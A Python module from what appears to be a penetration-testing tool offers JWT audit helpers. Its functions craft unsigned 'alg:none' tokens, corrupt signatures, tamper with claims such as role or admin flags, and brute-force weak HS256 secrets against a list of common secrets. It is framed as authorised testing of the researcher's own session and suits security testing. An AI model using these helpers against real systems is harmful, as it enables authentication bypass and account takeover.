"""
Ragnarök — lib/jwt_tools.py
Valhalla Security Labs

Standard, offline JWT security-testing helpers (stdlib only: base64, hmac,
hashlib, json). Used by the OAuth/auth stage to AUDIT a token's weaknesses.

Everything here operates on a token the researcher already holds (their OWN
session). Decoding is pure inspection. The sign/tamper helpers exist to craft a
minimally-modified copy of the researcher's own token so the stage can test one
thing: does the server accept a token it should reject (alg:none, broken
signature, expired, tampered claim)? That acceptance is the vulnerability. These
helpers never target another real user's token and never move money.

No cryptography package required: HS256 (HMAC-SHA256) signing + verification and
alg:none are stdlib. RS256/ES256 forging (algorithm-confusion exploitation) is
intentionally NOT implemented — the stage detects the opportunity and leaves
signed-exploit crafting to the researcher.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
from typing import Any, Optional


def b64url_decode(data: str) -> bytes:
    """Base64url-decode, tolerant of missing padding."""
    if isinstance(data, bytes):
        data = data.decode("ascii", errors="replace")
    pad = "=" * (-len(data) % 4)
    return base64.urlsafe_b64decode(data + pad)


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode("ascii").rstrip("=")


def is_jwt(token: str) -> bool:
    """Cheap structural check: three base64url segments, decodable JSON header."""
    if not token or token.count(".") != 2:
        return False
    try:
        head = json.loads(b64url_decode(token.split(".", 1)[0]))
        return isinstance(head, dict) and ("alg" in head or "typ" in head)
    except Exception:
        return False


def decode(token: str) -> Optional[dict]:
    """Decode (NOT verify) a JWT into {header, payload, signature_b64, segments}."""
    try:
        h_b64, p_b64, s_b64 = token.split(".")
        header = json.loads(b64url_decode(h_b64))
        payload = json.loads(b64url_decode(p_b64))
        return {"header": header, "payload": payload, "signature_b64": s_b64,
                "segments": (h_b64, p_b64, s_b64)}
    except Exception:
        return None


def _encode_segment(obj: dict) -> str:
    return b64url_encode(json.dumps(obj, separators=(",", ":"), sort_keys=False).encode("utf-8"))


def sign_hs256(header: dict, payload: dict, secret: str) -> str:
    """Produce a correctly HS256-signed token (used to test weak-secret / RS256→HS256)."""
    h = dict(header); h["alg"] = "HS256"
    signing_input = f"{_encode_segment(h)}.{_encode_segment(payload)}".encode("ascii")
    sig = hmac.new(secret.encode("utf-8"), signing_input, hashlib.sha256).digest()
    return f"{signing_input.decode('ascii')}.{b64url_encode(sig)}"


def make_alg_none(header: dict, payload: dict, variant: str = "none") -> str:
    """Craft an unsigned 'alg:none' token (and its case variants) — tests whether
    the server accepts unsigned tokens (classic JWT auth bypass)."""
    h = dict(header); h["alg"] = variant  # "none", "None", "NONE", "nOnE"
    return f"{_encode_segment(h)}.{_encode_segment(payload)}."


def tamper_signature(token: str) -> Optional[str]:
    """Return the token with its signature bytes flipped — tests whether the
    server verifies the signature at all (signature-not-checked bug)."""
    d = decode(token)
    if not d:
        return None
    h_b64, p_b64, _s = d["segments"]
    try:
        raw = b64url_decode(d["signature_b64"]) or b"\x00"
    except Exception:
        raw = b"\x00"
    flipped = bytes((b ^ 0xFF) for b in raw) if raw else b"\x00"
    return f"{h_b64}.{p_b64}.{b64url_encode(flipped)}"


def set_claims(token: str, changes: dict, *, keep_signature: bool = True) -> Optional[str]:
    """Return a copy of the token with payload claims changed. By default the
    original (now-invalid) signature is kept, so the test is purely 'does the
    server re-validate the signature after I change a claim?'. Used for benign
    proof claims (e.g. bump 'exp'), NOT for impersonating a specific real user."""
    d = decode(token)
    if not d:
        return None
    payload = dict(d["payload"]); payload.update(changes)
    h_b64, _p, s_b64 = d["segments"]
    new_p = _encode_segment(payload)
    if keep_signature:
        return f"{h_b64}.{new_p}.{s_b64}"
    return f"{h_b64}.{new_p}."


def crack_hs256_secret(token: str, wordlist: list[str], *, max_words: int = 20000) -> Optional[str]:
    """Offline HS256 secret recovery against the researcher's OWN token. If the
    app signs with a guessable secret, this finds it — proving a weak-secret bug.
    Returns the secret string if found, else None. Pure local computation."""
    d = decode(token)
    if not d or str(d["header"].get("alg", "")).upper() != "HS256":
        return None
    try:
        h_b64, p_b64, s_b64 = d["segments"]
        signing_input = f"{h_b64}.{p_b64}".encode("ascii")
        target = b64url_decode(s_b64)
    except Exception:
        return None
    for i, word in enumerate(wordlist):
        if i >= max_words:
            break
        if not word:
            continue
        cand = hmac.new(word.encode("utf-8"), signing_input, hashlib.sha256).digest()
        if hmac.compare_digest(cand, target):
            return word
    return None


# A small built-in starter wordlist of notoriously common JWT secrets. Point the
# stage at a bigger file (rockyou, jwt.secrets) for real coverage.
COMMON_JWT_SECRETS = [
    "secret", "secret123", "jwt_secret", "jwtsecret", "your-256-bit-secret",
    "your_jwt_secret", "changeme", "password", "admin", "key", "private",
    "supersecret", "super_secret", "mysecret", "token", "s3cr3t", "test",
    "default", "qwerty", "123456", "jwtkey", "app_secret", "signingkey",
    "HS256", "secretkey", "secret_key", "0", "null", "none",
]


def analyze_claims(payload: dict, now_epoch: float) -> dict:
    """Flag standard claim-validation weaknesses to look for server-side."""
    flags: list[str] = []
    exp = payload.get("exp")
    if exp is None:
        flags.append("no_exp_claim")
    else:
        try:
            if float(exp) < now_epoch:
                flags.append("token_already_expired")
        except (TypeError, ValueError):
            flags.append("exp_not_numeric")
    if "iat" not in payload:
        flags.append("no_iat_claim")
    if not payload.get("aud"):
        flags.append("no_aud_claim")
    if not payload.get("iss"):
        flags.append("no_iss_claim")
    # Identity/role claims that are interesting to tamper-test server-side
    identity_claims = [k for k in ("sub", "user_id", "uid", "id", "email", "username",
                                   "role", "roles", "scope", "scopes", "is_admin", "admin", "group")
                       if k in payload]
    return {"flags": flags, "identity_claims": identity_claims}
